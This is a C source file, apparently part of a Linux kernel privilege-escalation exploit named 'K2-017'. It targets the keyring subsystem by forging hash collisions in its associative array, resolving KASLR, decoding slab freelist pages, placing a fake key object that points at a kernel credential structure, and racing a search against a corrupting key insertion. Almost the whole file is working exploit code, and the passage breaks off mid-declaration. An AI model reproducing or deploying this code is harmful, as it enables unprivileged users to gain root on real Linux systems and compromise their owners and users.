/* Integrated K2-017 source builder and fatal trigger. Included by the harness. */

#define K2_COLLISION_KEYS 18U
#define K2_KEPT_CARRIERS 56U
#define K2_REBACK_GENERATIONS 0U
#define K2_REBACK_EXTRA 0U
#define K2_DIRECT_NODE_SLOT 5U
#define K2_DIRECT_NODE_LEAF_OFFSET (16U + K2_DIRECT_NODE_SLOT * 8U)
#define K2_SOURCE_PARENT_PERM UINT32_C(0x3f3f0000)
#define K2_PERMUTATIONS 120U
#define K2_LONG_DESC_MAX 128U
#define K2_SHORT_SEARCH_MAX 1048576U

extern int k2_runtime_support_dispatch(int argc, char **argv);
extern int k2_runtime_take_payload_capture(key_serial_t *ring,
                                            key_serial_t *serials,
                                            size_t capacity,
                                            size_t *count);

struct k2_collision_class {
    char descriptions[K2_COLLISION_KEYS][K2_LONG_DESC_MAX];
    size_t length;
    uint64_t hash;
    unsigned int fake_slot;
    unsigned int tested_prefixes;
    uint32_t descriptions_outlier;
    bool short_class;
};

struct k2_target_choice {
    const struct k2_static_target *target;
    struct k2_collision_class collision;
    uint64_t target_hash;
    unsigned int target_index;
};

struct k2_source_trigger {
    key_serial_t ring;
    char final_description[K2_LONG_DESC_MAX];
    uint64_t class_hash;
    uint64_t outlier_hash;
};

struct k2_source_keeper {
    pid_t pid;
    int release_fd;
};

struct k2_source_message {
    int rc;
    struct k2_source_trigger source;
};

struct k2_fatal_context {
    key_serial_t ring;
    const char *description;
    int cpu;
};

struct k2_short_bucket {
    uint32_t counters[K2_COLLISION_KEYS];
    unsigned int count;
};

static uint64_t k2_mult_64x32_and_fold(uint64_t x, uint32_t y)
{
    uint64_t hi = (uint64_t)(uint32_t)(x >> 32) * y;
    uint64_t lo = (uint64_t)(uint32_t)x * y;

    return lo + ((uint64_t)(uint32_t)hi << 32) + (uint32_t)(hi >> 32);
}

static uint64_t k2_key_hash(uint64_t type, uint64_t domain,
                            const unsigned char *description, size_t length,
                            bool keyring)
{
    uint64_t acc = k2_mult_64x32_and_fold(type, (uint32_t)length + 13U);

    acc = k2_mult_64x32_and_fold(acc, 9207U);
    acc = k2_mult_64x32_and_fold(acc, (uint32_t)domain);
    acc = k2_mult_64x32_and_fold(acc, 9207U);
    for (size_t off = 0; off < length; off += 4) {
        uint32_t piece = 0;
        size_t remaining = length - off;
        size_t bytes = remaining < sizeof(piece) ? remaining : sizeof(piece);

        memcpy(&piece, description + off, bytes);
        acc = k2_mult_64x32_and_fold(acc, piece);
        acc = k2_mult_64x32_and_fold(acc, 9207U);
    }
    if (!keyring && (acc & 0xfU) == 0)
        acc |= (acc >> 60) | 1U;
    else if (keyring && (acc & 0xfU) != 0)
        acc = (acc + (acc << 4)) & ~UINT64_C(0xf);
    return acc;
}

static bool k2_no_nul_u64(uint64_t value)
{
    for (unsigned int i = 0; i < 8; i++)
        if (((value >> (i * 8)) & 0xffU) == 0)
            return false;
    return true;
}

static void k2_generate_permutations_recursive(unsigned char out[120][5],
                                                unsigned char current[5],
                                                bool used[5], unsigned int depth,
                                                unsigned int *count)
{
    if (depth == 5) {
        memcpy(out[*count], current, 5);
        (*count)++;
        return;
    }
    for (unsigned int i = 0; i < 5; i++) {
        if (used[i])
            continue;
        used[i] = true;
        current[depth] = (unsigned char)i;
        k2_generate_permutations_recursive(out, current, used, depth + 1,
                                           count);
        used[i] = false;
    }
}

static void k2_generate_permutations(unsigned char out[120][5])
{
    unsigned char current[5] = {0};
    bool used[5] = {false};
    unsigned int count = 0;

    k2_generate_permutations_recursive(out, current, used, 0, &count);
    if (count != K2_PERMUTATIONS) {
        fprintf(stderr, "permutation generator produced %u\n", count);
        abort();
    }
}

static int k2_build_direct_collision(uint64_t type, uint64_t domain,
                                     uint64_t fake_leaf,
                                     uint64_t target_hash,
                                     struct k2_collision_class *result)
{
    static const char alphabet[] = "ACEGIKMOQSUWYacegikmoqsuwy13579";
    static const unsigned char chunks[5][4] = {
        {'a', 'a', 'a', 'a'}, {'b', 'b', 'b', 'b'},
        {'c', 'c', 'c', 'c'}, {'d', 'd', 'd', 'd'},
        {'A', 'A', 'A', 'v'},
    };
    unsigned char permutations[K2_PERMUTATIONS][5];
    char descriptions[K2_PERMUTATIONS][K2_LONG_DESC_MAX];
    uint64_t hashes[K2_PERMUTATIONS];
    /* The retained old shortcut skips four hash bits.  When its chained new
     * shortcut is miscast as a node, the first selected slot is therefore
     * bits 4..7 of the target/class low byte. */
    unsigned int fake_slot = (unsigned int)((target_hash >> 4) & 0xfU);
    size_t chosen_offset, prefix_length, description_length;
    unsigned int prefix_tests = 0;

    if (!(target_hash & 1U) || fake_slot < 5 || fake_slot >= 16 ||
        !k2_no_nul_u64(fake_leaf))
        return -EINVAL;
    chosen_offset = 6 + 8 * (fake_slot - 5);
    prefix_length = (chosen_offset + 8 + 3) & ~(size_t)3;
    if (prefix_length < 40)
        prefix_length = 40;
    description_length = prefix_length + 21;
    if (description_length + 1 > K2_LONG_DESC_MAX)
        return -E2BIG;
    k2_generate_permutations(permutations);

    for (size_t ai = 0; ai < sizeof(alphabet) - 1; ai++) {
        for (size_t bi = 0; bi < 16; bi++) {
            unsigned char prefix[K2_LONG_DESC_MAX];

            prefix_tests++;
            memset(prefix, 'Q', prefix_length);
            prefix[0] = (unsigned char)alphabet[ai];
            prefix[1] = (unsigned char)alphabet[bi];
            for (unsigned int byte = 0; byte < 8; byte++)
                prefix[chosen_offset + byte] =
                    (unsigned char)(fake_leaf >> (56 - byte * 8));

            for (unsigned int p = 0; p < K2_PERMUTATIONS; p++) {
                size_t off = prefix_length;

                memcpy(descriptions[p], prefix, prefix_length);
                for (unsigned int c = 0; c < 5; c++) {
                    memcpy(descriptions[p] + off,
                           chunks[permutations[p][c]], 4);
                    off += 4;
                }
                descriptions[p][off++] = 'Q';
                descriptions[p][off] = 0;
                hashes[p] = k2_key_hash(type, domain,
                    (const unsigned char *)descriptions[p], off, false);
            }

            for (unsigned int p = 0; p < K2_PERMUTATIONS; p++) {
                unsigned int matches = 0;

                if ((hashes[p] & 0xffU) != (target_hash & 0xffU) ||
                    !(hashes[p] & 1U) || !(description_length & 1U))
                    continue;
                for (unsigned int q = 0; q < K2_PERMUTATIONS; q++)
                    matches += hashes[q] == hashes[p];
                if (matches < K2_COLLISION_KEYS)
                    continue;
                memset(result, 0, sizeof(*result));
                result->length = description_length;
                result->hash = hashes[p];
                result->fake_slot = fake_slot;
                result->tested_prefixes = prefix_tests;
                matches = 0;
                for (unsigned int q = 0;
                     q < K2_PERMUTATIONS && matches < K2_COLLISION_KEYS; q++) {
                    if (hashes[q] != hashes[p])
                        continue;
                    memcpy(result->descriptions[matches], descriptions[q],
                           description_length + 1);
                    matches++;
                }
                return 0;
            }
        }
    }
    return -ENOENT;
}

static int k2_select_target(uint64_t slide, uint64_t fake_leaf,
                            struct k2_target_choice *choice)
{
    uint64_t type = H_KEY_TYPE_USER_LINK + slide;
    uint64_t domain = H_DEFAULT_DOMAIN_TAG_LINK + slide;

    for (unsigned int i = 0; i < K2_STATIC_TARGET_COUNT; i++) {
        const struct k2_static_target *target = &k2_static_targets[i];
        uint64_t hash = k2_key_hash(type, domain, target->description,
                                    target->length, false);
        unsigned int shortcut_slot = (unsigned int)((hash >> 4) & 0xfU);
        unsigned int payload_slot = (unsigned int)((hash >> 8) & 0xfU);
        int rc;

        /* First route through an encodable long-description word to tagged
         * node F|1.  That node hop advances the walk from level 4 to level 8,
         * so hash bits 8..11 must select payload-node slot 5, which is before
         * fake->user and fake->last_used_at and contains leaf F. */
        if (!(hash & 1U) || shortcut_slot < 5 || shortcut_slot >= 16 ||
            payload_slot != K2_DIRECT_NODE_SLOT)
            continue;
        rc = k2_build_direct_collision(type, domain, fake_leaf | 1U, hash,
                                       &choice->collision);
        if (rc == 0) {
            choice->target = target;
            choice->target_hash = hash;
            choice->target_index = i;
            return 0;
        }
        if (rc != -ENOENT)
            return rc;
    }
    return -ENOENT;
}

static int k2_find_outlier(uint64_t type, uint64_t domain,
                           uint64_t class_hash, char output[32],
                           uint64_t *outlier_hash)
{
    for (uint32_t counter = 0; counter < K2_SHORT_SEARCH_MAX; counter++) {
        int length = snprintf(output, 32, "z%08x", counter);
        uint64_t hash;

        if (length != 9)
            return -EIO;
        hash = k2_key_hash(type, domain, (const unsigned char *)output,
                           (size_t)length, false);
        if ((hash & 0xfU) == (class_hash & 0xfU) &&
            (hash & 0xffU) != (class_hash & 0xffU)) {
            *outlier_hash = hash;
            return 0;
        }
    }
    return -ENOENT;
}

static int k2_add_user_description(key_serial_t ring, const char *description,
                                   key_serial_t *serial_out)
{
    long serial = add_key_raw("user", description, "x", 1, ring);

    if (serial < 0)
        return -errno;
    if (serial_out)
        *serial_out = (key_serial_t)serial;
    return 0;
}

static int k2_prepare_source(const struct k2_collision_class *collision,
                             uint64_t type, uint64_t domain,
                             key_serial_t destination,
                             struct k2_source_trigger *source,
                             const char *target_description,
                             size_t target_length, int add_target)
{
    char ring_description[64], outlier[32];
    key_serial_t serial = 0, outlier_serial = 0;
    long value;
    int rc;

    snprintf(ring_description, sizeof(ring_description),
             "k2-integrated-source-%ld", (long)getpid());
    value = add_key_raw("keyring", ring_description, NULL, 0,
                        destination);
    if (value < 0)
        return -errno;
    source->ring = (key_serial_t)value;
    if (add_target == 2) {
        value = add_key_raw("user", target_description, "x", 1,
                            source->ring);
        if (value < 0)
            return -errno;
        printf("INTEGRATED_TARGET_KEY_EARLY serial=%ld len=%zu\n",
               value, target_length);
    }
    source->class_hash = collision->hash;
    for (unsigned int i = 0; i < 16; i++) {
        rc = k2_add_user_description(source->ring,
                                     collision->descriptions[i], &serial);
        if (rc)
            return rc;
    }
    if (getenv("K2_DEEP_OUTLIER")) {
        /* Deep shape: the outlier shares the full hash/x/type/domain with the
         * class keys, so it diverges at the description suffix node (where the
         * fake leaf lives), not at the hash level. */
        rc = k2_add_user_description(source->ring,
                                     collision->descriptions[16],
                                     &outlier_serial);
        if (rc)
            return rc;
        memcpy(outlier, "deep", sizeof("deep"));
        source->outlier_hash = collision->hash;
        memcpy(source->final_description, collision->descriptions[17],
               collision->length + 1);
    } else {
        if (collision->short_class) {
            snprintf(outlier, sizeof(outlier), "q%05x",
                     collision->descriptions_outlier);
            source->outlier_hash = k2_key_hash(type, domain,
                                               (const unsigned char *)outlier,
                                               strlen(outlier), false);
        } else {
            rc = k2_find_outlier(type, domain, collision->hash, outlier,
                                 &source->outlier_hash);
            if (rc)
                return rc;
        }
        rc = k2_add_user_description(source->ring, outlier, &outlier_serial);
        if (rc)
            return rc;
        memcpy(source->final_description, collision->descriptions[16],
               collision->length + 1);
    }
    value = keyctl_raw(KEYCTL_UNLINK, (unsigned long)outlier_serial,
                       (unsigned long)source->ring, 0, 0);
    if (value < 0)
        return -errno;
    if (add_target == 1) {
        /* Experimental: put a real key with the search description into the
         * ring so KEYCTL_SEARCH finds it and parks in key_link before the
         * fatal insertion corrupts the class subtree. */
        value = add_key_raw("user", target_description, "x", 1,
                            source->ring);
        if (value < 0)
            return -errno;
        printf("INTEGRATED_TARGET_KEY_ADDED serial=%ld len=%zu\n",
               value, target_length);
    }
    printf("INTEGRATED_SOURCE_READY ring=%d class_hash=%#018" PRIx64
           " outlier_hash=%#018" PRIx64 " desc_len=%zu\n",
           source->ring, source->class_hash, source->outlier_hash,
           collision->length);
    return 0;
}

static int k2_fd_write_all(int fd, const void *buffer, size_t length)
{
    const unsigned char *p = buffer;

    while (length) {
        ssize_t done = write(fd, p, length);

        if (done < 0) {
            if (errno == EINTR)
                continue;
            return -errno;
        }
        if (done == 0)
            return -EIO;
        p += done;
        length -= (size_t)done;
    }
    return 0;
}

static int k2_fd_read_all(int fd, void *buffer, size_t length)
{
    unsigned char *p = buffer;

    while (length) {
        ssize_t done = read(fd, p, length);

        if (done < 0) {
            if (errno == EINTR)
                continue;
            return -errno;
        }
        if (done == 0)
            return -EPIPE;
        p += done;
        length -= (size_t)done;
    }
    return 0;
}

static void k2_release_isolated_source(struct k2_source_keeper *keeper)
{
    if (keeper->release_fd >= 0) {
        close(keeper->release_fd);
        keeper->release_fd = -1;
    }
    if (keeper->pid > 0) {
        while (waitpid(keeper->pid, NULL, 0) < 0 && errno == EINTR)
            ;
        keeper->pid = -1;
    }
}

static int k2_prepare_isolated_source(
    const struct k2_collision_class *collision, uint64_t type,
    uint64_t domain, const char *target_description, size_t target_length,
    int add_target, struct k2_source_trigger *source,
    struct k2_source_keeper *keeper)
{
    struct k2_source_message message = {0};
    int result_pipe[2] = {-1, -1};
    int release_pipe[2] = {-1, -1};
    pid_t pid;
    int rc;

    if (pipe2(result_pipe, O_CLOEXEC) < 0 ||
        pipe2(release_pipe, O_CLOEXEC) < 0) {
        rc = -errno;
        goto error;
    }
    pid = fork();
    if (pid < 0) {
        rc = -errno;
        goto error;
    }
    if (pid == 0) {
        char session_name[64];
        char release_byte;
        long session;

        close(result_pipe[0]);
        close(release_pipe[1]);
        snprintf(session_name, sizeof(session_name),
                 "k2-source-session-%ld", (long)getpid());
        session = keyctl_raw(KEYCTL_JOIN_SESSION_KEYRING,
                             (unsigned long)session_name, 0, 0, 0);
        if (session < 0)
            message.rc = -errno;
        else {
            message.rc = k2_prepare_source(collision, type, domain,
                                           KEY_SPEC_SESSION_KEYRING,
                                           &message.source, target_description,
                                           target_length, add_target);
            /* The parent deliberately does not possess the child's private
             * session ring.  Grant the same UID explicit Search and Write on
             * the isolated source so direct serial lookup, search and the
             * fatal seventeenth add remain authorized without linking the
             * corrupt ring into the parent's credential graph. */
            if (message.rc == 0 &&
                keyctl_raw(KEYCTL_SETPERM,
                           (unsigned long)message.source.ring,
                           K2_SOURCE_PARENT_PERM, 0, 0) < 0)
                message.rc = -errno;
        }
        fflush(stdout);
        (void)k2_fd_write_all(result_pipe[1], &message, sizeof(message));
        close(result_pipe[1]);
        if (message.rc == 0) {
            while (read(release_pipe[0], &release_byte, 1) < 0 &&
                   errno == EINTR)
                ;
        }
        close(release_pipe[0]);
        _exit(message.rc == 0 ? 0 : 1);
    }

    close(result_pipe[1]);
    result_pipe[1] = -1;
    close(release_pipe[0]);
    release_pipe[0] = -1;
    rc = k2_fd_read_all(result_pipe[0], &message, sizeof(message));
    close(result_pipe[0]);
    result_pipe[0] = -1;
    if (rc || message.rc) {
        close(release_pipe[1]);
        release_pipe[1] = -1;
        while (waitpid(pid, NULL, 0) < 0 && errno == EINTR)
            ;
        return rc ? rc : message.rc;
    }
    *source = message.source;
    keeper->pid = pid;
    keeper->release_fd = release_pipe[1];
    printf("INTEGRATED_SOURCE_ISOLATED keeper_pid=%ld ring=%d"
           " parent_cred_graph_contains_source=0\n",
           (long)pid, source->ring);
    return 0;

error:
    if (result_pipe[0] >= 0)
        close(result_pipe[0]);
    if (result_pipe[1] >= 0)
        close(result_pipe[1]);
    if (release_pipe[0] >= 0)
        close(release_pipe[0]);
    if (release_pipe[1] >= 0)
        close(release_pipe[1]);
    return rc;
}

static int k2_issue_fatal_add(void *context)
{
    struct k2_fatal_context *fatal = context;
    long serial;
    int rc = pin_current_thread(fatal->cpu);

    if (rc)
        return rc;
    printf("INTEGRATED_FATAL_ADD cpu=%d source=%d; syscall should not return\n",
           fatal->cpu, fatal->ring);
    serial = add_key_raw("user", fatal->description, "x", 1, fatal->ring);
    if (serial < 0)
        return -errno;
    printf("UNEXPECTED_FATAL_ADD_RETURN serial=%ld\n", serial);
    return -EUCLEAN;
}

static uint64_t k2_index_x(const struct k2_static_target *target)
{
    unsigned char packed[8] = {0};
    uint64_t value;

    packed[0] = (unsigned char)target->length;
    packed[1] = (unsigned char)(target->length >> 8);
    memcpy(packed + 2, target->description, 6);
    memcpy(&value, packed, sizeof(value));
    return value;
}

static int k2_choose_head_leaf(const struct freelist_solution *solution,
                               uint64_t *payload, uint64_t *fake_leaf)
{
    uint64_t base = solution->base;
    unsigned int slot;

    if (solution->head < 0 ||
        solution->head >= H_USER_PAYLOAD_OBJECTS_PER_SLAB)
        return -EINVAL;
    slot = (unsigned int)solution->head;
    *payload = base + (uint64_t)slot * H_USER_PAYLOAD_BUCKET;
    *fake_leaf = *payload + H_USER_PAYLOAD_HEADER;
    return k2_no_nul_u64(*fake_leaf) ? 0 : -EINVAL;
}

static int k2_choose_fake_leaf(uint64_t base, uint64_t *payload,
                               uint64_t *fake_leaf)
{
    for (unsigned int slot = 0; slot < H_USER_PAYLOAD_OBJECTS_PER_SLAB;
         slot++) {
        uint64_t candidate_payload =
            base + (uint64_t)slot * H_USER_PAYLOAD_BUCKET;
        uint64_t candidate_fake = candidate_payload + H_USER_PAYLOAD_HEADER;

        if (k2_no_nul_u64(candidate_fake)) {
            *payload = candidate_payload;
            *fake_leaf = candidate_fake;
            return 0;
        }
    }
    return -ENOENT;
}

static const struct kr_profile *k2_find_profile(const char *name)
{
    for (size_t i = 0; i < KR_PROFILE_COUNT; i++)
        if (strcmp(name, kr_profiles[i].name) == 0)
            return &kr_profiles[i];
    return NULL;
}

static int k2_kernel_has_kasan(void)
{
    FILE *f = fopen("/proc/kallsyms", "r");
    char line[512];
    int found = 0;

    if (!f)
        return 0;
    while (fgets(line, sizeof(line), f))
        if (strstr(line, " kasan_report")) {
            found = 1;
            break;
        }
    fclose(f);
    return found;
}

static void k2_make_short_description(uint32_t counter, char output[7])
{
    if (snprintf(output, 7, "q%05x", counter) != 6) {
        fputs("short description formatting failed\n", stderr);
        abort();
    }
}

static int k2_find_short_shape(uint64_t type, uint64_t domain,
                               uint32_t same[K2_COLLISION_KEYS],
                               uint32_t *outlier)
{
    struct k2_short_bucket buckets[256] = {{{0}, 0}};

    for (uint32_t counter = 0; counter < K2_SHORT_SEARCH_MAX; counter++) {
        char description[7];
        unsigned int byte;

        k2_make_short_description(counter, description);
        byte = (unsigned int)(k2_key_hash(type, domain,
            (const unsigned char *)description, 6, false) & 0xffU);
        if (buckets[byte].count < K2_COLLISION_KEYS)
            buckets[byte].counters[buckets[byte].count++] = counter;
        for (unsigned int candidate = 0; candidate < 256; candidate++) {
            if (buckets[candidate].count < K2_COLLISION_KEYS)
                continue;
            for (unsigned int other = candidate & 0xfU; other < 256;
                 other += 16) {
                if (other == candidate || buckets[other].count == 0)
                    continue;
                memcpy(same, buckets[candidate].counters,
                       sizeof(buckets[candidate].counters));
                *outlier = buckets[other].counters[0];
                return 0;
            }
        }
    }
    return -ENOENT;
}

static int k2_add_short_key(key_serial_t ring, uint32_t counter,
                            key_serial_t *serial_out)
{
    char description[7];

    k2_make_short_description(counter, description);
    return k2_add_user_description(ring, description, serial_out);
}

static int run_k2_vuln_trigger(const char *profile_name)
{
    const struct kr_profile *profile = k2_find_profile(profile_name);
    struct keyring_kaslr_result kaslr;
    uint32_t same[K2_COLLISION_KEYS], outlier;
    key_serial_t ring, serial = 0, outlier_serial = 0;
    uint64_t type, domain;
    char ring_description[64];
    long value;
    int rc;

    if (!profile)
        return -EINVAL;
    if (geteuid() == 0)
        return -EPERM;
    rc = keyring_kaslr_resolve(profile_name, 1, &kaslr);
    if (rc)
        return rc;
    type = kaslr.text_base + (profile->type_link - profile->text_link);
    domain = kaslr.text_base + (profile->domain_link - profile->text_link);
    rc = k2_find_short_shape(type, domain, same, &outlier);
    if (rc)
        return rc;
    snprintf(ring_description, sizeof(ring_description),
             "k2-vuln-trigger-%ld", (long)getpid());
    value = add_key_raw("keyring", ring_description, NULL, 0,
                        KEY_SPEC_PROCESS_KEYRING);
    if (value < 0)
        return -errno;
    ring = (key_serial_t)value;
    for (unsigned int i = 0; i < 16; i++) {
        rc = k2_add_short_key(ring, same[i], &serial);
        if (rc)
            return rc;
    }
    rc = k2_add_short_key(ring, outlier, &outlier_serial);
    if (rc)
        return rc;
    value = keyctl_raw(KEYCTL_UNLINK, (unsigned long)outlier_serial,
                       (unsigned long)ring, 0, 0);
    if (value < 0)
        return -errno;
    printf("VULN_TRIGGER_READY profile=%s slide=%#" PRIx64 " ring=%d\n",
           profile_name, kaslr.slide, ring);
    rc = k2_add_short_key(ring, same[16], &serial);
    if (rc)
        return rc;
    printf("UNEXPECTED_VULN_TRIGGER_RETURN serial=%d\n", serial);
    return -EUCLEAN;
}

static int run_integrated_selftest(void)
{
    static const uint64_t fake_leaves[] = {
        UINT64_C(0xffff8880e50db018),
        UINT64_C(0xffff8881a2345118),
        UINT64_C(0xffff8882ff101118),
        UINT64_C(0xffff8883abcde118),
    };
    unsigned int min_class = UINT_MAX, max_class = 0, max_target = 0;
    unsigned int profile_count = 0, fingerprint_count = 0, collisions = 0;
    char *support_selftest[] = {
        "k2_runtime_support", "--selftest", NULL,
    };

    for (size_t sample = 0; sample < ARRAY_SIZE(fake_leaves); sample++) {
        for (uint64_t slide = 0; slide < UINT64_C(0x40000000);
             slide += UINT64_C(0x01000000)) {
            struct k2_target_choice choice = {0};
            unsigned int class_count = 0;
            int rc = k2_select_target(slide, fake_leaves[sample], &choice);

            if (rc) {
                fprintf(stderr,
                        "INTEGRATED_SELFTEST_FAIL sample=%zu fake=%#" PRIx64
                        " slide=%#" PRIx64 " rc=%d\n",
                        sample, fake_leaves[sample], slide, rc);
                return 1;
            }
            for (unsigned int i = 0; i < K2_COLLISION_KEYS; i++) {
                uint64_t hash = k2_key_hash(H_KEY_TYPE_USER_LINK + slide,
                    H_DEFAULT_DOMAIN_TAG_LINK + slide,
                    (const unsigned char *)choice.collision.descriptions[i],
                    choice.collision.length, false);
                class_count += hash == choice.collision.hash;
            }
            if (class_count != K2_COLLISION_KEYS ||
                (choice.collision.hash & 0xffU) !=
                (choice.target_hash & 0xffU))
                return 1;
            if (class_count < min_class)
                min_class = class_count;
            if (class_count > max_class)
                max_class = class_count;
            if (choice.target_index > max_target)
                max_target = choice.target_index;
        }
    }
    if (keyring_kaslr_selftest(&profile_count, &fingerprint_count,
                               &collisions) != 0)
        return 1;
    for (size_t p = 0; p < KR_PROFILE_COUNT; p++) {
        uint32_t same[K2_COLLISION_KEYS], outlier;
        uint64_t same_hash, outlier_hash;
        char description[7];

        if (k2_find_short_shape(kr_profiles[p].type_link,
                                kr_profiles[p].domain_link,
                                same, &outlier) != 0)
            return 1;
        k2_make_short_description(same[0], description);
        same_hash = k2_key_hash(kr_profiles[p].type_link,
            kr_profiles[p].domain_link,
            (const unsigned char *)description, 6, false);
        k2_make_short_description(outlier, description);
        outlier_hash = k2_key_hash(kr_profiles[p].type_link,
            kr_profiles[p].domain_link,
            (const unsigned char *)description, 6, false);
        if ((same_hash & 0xfU) != (outlier_hash & 0xfU) ||
            (same_hash & 0xffU) == (outlier_hash & 0xffU))
            return 1;
    }
    if (k2_runtime_support_dispatch(2, support_selftest) != 0)
        return 1;
    printf("INTEGRATED_SELFTEST_PASS samples=%zu slides=64 cases=%zu "
           "class_min=%u class_max=%u "
           "max_target_index=%u static_targets=%zu kaslr_profiles=%u "
           "fingerprints=%u fingerprint_collisions=%u short_profiles=%zu "
           "runtime_support=PASS\n",
           ARRAY_SIZE(fake_leaves), ARRAY_SIZE(fake_leaves) * 64,
           min_class, max_class, max_target,
           (size_t)K2_STATIC_TARGET_COUNT, profile_count, fingerprint_count,
           collisions, (size_t)KR_PROFILE_COUNT);
    return 0;
}

static int run_integrated_chain(const char *payload_page_path,
                                const char *filp_page_path, int search_cpu,
                                unsigned int timeout_ms, size_t spray_count)
{
    unsigned char payload_page[4096], filp_page[4096];
    unsigned char fake[H_DIRECT_FAKE_BYTES];
    uint64_t encoded[H_USER_PAYLOAD_OBJECTS_PER_SLAB];
    struct freelist_solution solution;
    struct keyring_kaslr_result kaslr;
    struct k2_target_choice choice = {0};
    struct k2_source_trigger source = {0};
    struct k2_source_keeper source_keeper = {.pid = -1, .release_fd = -1};
    struct k2_prep_gate prep_gate = {0};
    struct k2_fatal_context fatal;
    struct fake_spec fake_spec;
    key_serial_t carrier_ring;
    key_serial_t carriers[K2_KEPT_CARRIERS];
    size_t carrier_count = 0;
    uint64_t cred, payload, fake_leaf;
    unsigned int cred_hits, add_target = 0;
    char fake_path[128], serial_path[128];
    int rc;

    if (geteuid() == 0)
        return -EPERM;
    rc = read_page_file(payload_page_path, payload_page);
    if (rc)
        return rc;
    extract_freelist_words(payload_page, encoded);
    rc = solve_freelist(encoded, &solution);
    if (rc)
        return rc;
    rc = k2_choose_fake_leaf(solution.base, &payload, &fake_leaf);
    if (rc)
        return rc;
    rc = read_page_file(filp_page_path, filp_page);
    if (rc)
        return rc;
    rc = scan_filp_cred(filp_page, &cred, &cred_hits);
    if (rc)
        return rc;
    rc = keyring_kaslr_resolve("lts-6.12.114", 1, &kaslr);
    if (rc)
        return rc;
    rc = k2_select_target(kaslr.slide, fake_leaf, &choice);
    if (rc)
        return rc;
    fake_spec = (struct fake_spec){
        .cred = cred,
        .type = H_KEY_TYPE_USER_LINK + kaslr.slide,
        .domain_tag = H_DEFAULT_DOMAIN_TAG_LINK + kaslr.slide,
        .description = choice.target->link_address + kaslr.slide,
        .hash = choice.target_hash,
        .x = k2_index_x(choice.target),
    };
    build_direct_fake(fake, &fake_spec);
    /* Overlay the fake key with the terminal assoc-array node used by the
     * transient K2 traversal.  Slots 0..4 retain the odd 0x11 fill and are
     * therefore meta entries; selected slot 5 is an untagged leaf pointing
     * back to the same fully controlled fake key. */
    put_u64(fake + K2_DIRECT_NODE_LEAF_OFFSET, fake_leaf);
    rc = validate_gadget_fake(fake);
    if (rc)
        return rc;

    rc = k2_runtime_take_payload_capture(&carrier_ring, carriers,
                                         ARRAY_SIZE(carriers),
                                         &carrier_count);
    if (rc)
        return rc;
    if (carrier_count < H_USER_PAYLOAD_OBJECTS_PER_SLAB)
        return -ENOSPC;
    /* Build and isolate the corrupt source before rebacking decoded B.  The
     * previous order spent source-construction time after hundreds of payload
     * updates, allowing RCU callbacks to wipe/free older fake objects before
     * the transient search began. */
    {
        const char *add_target_env = getenv("K2_ADD_TARGET");

        if (add_target_env)
            add_target = atoi(add_target_env) ? 1 : 0;
    }
    rc = k2_prepare_isolated_source(&choice.collision, fake_spec.type,
                                    fake_spec.domain_tag,
                                    (const char *)choice.target->description,
                                    choice.target->length, add_target,
                                    &source, &source_keeper);
    if (rc)
        return rc;
    dev_trace_filter_target(payload);
    /* Pre-arm D and every worker before touching the critical allocator
     * boundary.  Seven-generation receipts place decoded B somewhere in the
     * wide final batch (observed owners 2, 38, 40 and 44), disproving any
     * fixed carrier/slot assumption.  A target-filtered trace showed that six
     * normal generations can already place a carrier in B.  Keep the captured
     * 56 carriers live but issue no replacement generations; the immediately
     * following 512 blocked user_preparse(208) allocations widen the live
     * population above the receipt-derived 336-object CPU/barn bound, forcing
     * decoded B to be rebacked entirely by uniquely identified direct fakes. */
    rc = k2_prep_gate_prepare(&prep_gate, carriers, carrier_count, fake,
                               (const char *)choice.target->description,
                               search_cpu == 0 ? 1 : 0, search_cpu);
    if (rc) {
        k2_release_isolated_source(&source_keeper);
        return rc;
    }
    rc = pin_current_thread(1);
    if (rc) {
        k2_release_isolated_source(&source_keeper);
        return rc;
    }
#if K2_REBACK_GENERATIONS > 0
    for (unsigned int generation = 0;
         generation < K2_REBACK_GENERATIONS; generation++) {
        for (size_t i = 0; i < carrier_count; i++) {
            rc = update_carrier(carriers[i], fake);
            if (rc) {
                k2_release_isolated_source(&source_keeper);
                return rc;
            }
        }
    }
#endif
    rc = k2_prep_gate_launch(&prep_gate);
    if (rc) {
        k2_release_isolated_source(&source_keeper);
        return rc;
    }
    printf("INTEGRATED_REBACK_SPRAY carriers=%zu generations=%u extra=%u updates=%zu"
           " sheaf_capacity=28 cached_object_bound=336\n",
           carrier_count, K2_REBACK_GENERATIONS, K2_REBACK_EXTRA,
           carrier_count * (size_t)K2_REBACK_GENERATIONS +
           K2_REBACK_EXTRA);
    snprintf(fake_path, sizeof(fake_path), "/tmp/k2-integrated-%ld.fake",
             (long)getpid());
    snprintf(serial_path, sizeof(serial_path),
             "/tmp/k2-integrated-%ld.serials", (long)getpid());
    rc = write_exact_file(fake_path, fake, sizeof(fake));
    if (!rc)
        rc = write_serial_file(serial_path, carriers, carrier_count);
    if (rc)
        goto out;
    fatal = (struct k2_fatal_context){
        .ring = source.ring,
        .description = source.final_description,
        .cpu = search_cpu == 0 ? 1 : 0,
    };
    printf("INTEGRATED_READY slide=%#" PRIx64 " payload=%#" PRIx64
           " fake=%#" PRIx64 " cred=%#" PRIx64 " cred_hits=%u "
           "target_index=%u target_hash=%#" PRIx64
           " shortcut_slot=%u payload_node_slot=%u"
           " target_link=%#" PRIx64 " search_cpu=%d "
           "trigger_cpu=%d\n",
           kaslr.slide, payload, fake_leaf, cred, cred_hits,
           choice.target_index, choice.target_hash,
           choice.collision.fake_slot, K2_DIRECT_NODE_SLOT,
           choice.target->link_address + kaslr.slide, search_cpu, fatal.cpu);
    rc = run_race_once(source.ring, "user",
                       (const char *)choice.target->description,
                       search_cpu, timeout_ms, fake_path, serial_path,
                       spray_count, false, true, k2_issue_fatal_add, &fatal,
                       &prep_gate);
out:
    k2_release_isolated_source(&source_keeper);
    unlink(fake_path);
    unlink(serial_path);
    return rc;
}


/* ---- simplified "head" chain -------------------------------------------------
 * Instead of the 640-worker prep gate, use the decoded freelist head as the
 * fake leaf.  One carrier update allocates the captured page's head object and
 * places the fake there; then a helper thread performs the fatal insertion and
 * the main thread searches the corrupted ring directly.  This avoids the
 * target-owner/reback ordering that the published integrated harness assumes.
 */

struct head_fatal_arg {
    key_serial_t ring;
    char description[K2_LONG_DESC_MAX];
};

static int k2_build_short_class(uint64_t type, uint64_t domain,
                                unsigned int low_byte,
                                struct k2_collision_class *result);

static int run_short_chain(const char *payload_page_path,
                           const char *filp_page_path, int search_cpu,
                           unsigned int timeout_ms);

static int run_head_chain(const char *payload_page_path,
